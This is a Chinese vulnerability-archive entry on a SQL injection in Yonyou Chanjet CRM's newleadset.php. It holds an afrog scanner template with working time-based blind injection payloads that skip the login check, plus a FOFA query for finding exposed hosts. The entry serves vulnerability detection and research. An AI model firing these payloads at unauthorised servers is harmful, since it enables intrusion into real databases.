---
title: 'yongyou-crm-newleadset-sqli: 用友畅捷通CRM newleadset SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友畅捷通CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-crm-newleadset-sqli.yaml
biupoc_url: https://poc.biu.life/ti/3IwiXlo6PFH6Bgo9Bxo0pCOojwO0YmwxHe9BbC6_2QB_P_STdFvstvrxNTj2Ba7xvcWi1jhQ_Lsx08-g-XhQlc56rpl4qe-EuKJ4yo9Q6-b8BsqCWMC24kp8cGXA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%95%85%E6%8D%B7%E9%80%9ACRM%E7%B3%BB%E7%BB%9Fnewleadset.php%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3093084.html
- https://ddpoc.com/DVB-2024-8065.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/3108500.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
---

# yongyou-crm-newleadset-sqli: 用友畅捷通CRM newleadset SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3IwiXlo6PFH6Bgo9Bxo0pCOojwO0YmwxHe9BbC6_2QB_P_STdFvstvrxNTj2Ba7xvcWi1jhQ_Lsx08-g-XhQlc56rpl4qe-EuKJ4yo9Q6-b8BsqCWMC24kp8cGXA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友畅捷通CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

畅捷CRM系统newleadset存在SQL注入漏洞 ，攻击者可以利用该漏洞获取网站后台数据库敏感信息。FOFA: app="畅捷通-畅捷CRM"

## PoC

```yaml
id: yongyou-crm-newleadset-sqli

info:
  name: 用友畅捷通CRM newleadset SQL 注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    畅捷CRM系统newleadset存在SQL注入漏洞 ，攻击者可以利用该漏洞获取网站后台数据库敏感信息。
    FOFA: app="畅捷通-畅捷CRM"
  reference:
    - https://mp.weixin.qq.com/s/H7C-qVmGBU0Xv7qHy0xSrQ
  tags: yongyou,crm,sqli
  created: 2025/08/29

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /lead/newleadset.php?new_id=1&gblOrgID=1+AND+(SELECT+5244+FROM+(SELECT(SLEEP(5)))HAjH)--+-&DontCheckLogin=1
    expression: >-
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /lead/newleadset.php?new_id=1&gblOrgID=1+AND+(SELECT+5244+FROM+(SELECT(SLEEP(10)))HAjH)--+-&DontCheckLogin=1
    expression: >-
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yongyou-crm-newleadset-sqli-用友畅捷通crm-newleadset-sql-注入漏洞.yaml`](../../pocs/2025/2025_yongyou-crm-newleadset-sqli-用友畅捷通crm-newleadset-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yongyou-crm-newleadset-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%95%85%E6%8D%B7%E9%80%9ACRM%E7%B3%BB%E7%BB%9Fnewleadset.php%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3093084.html
- https://ddpoc.com/DVB-2024-8065.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/3108500.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://www.sxcast.edu.cn/uploadfile/ueditor/file/202510/1761869308d5a4ea.pdf
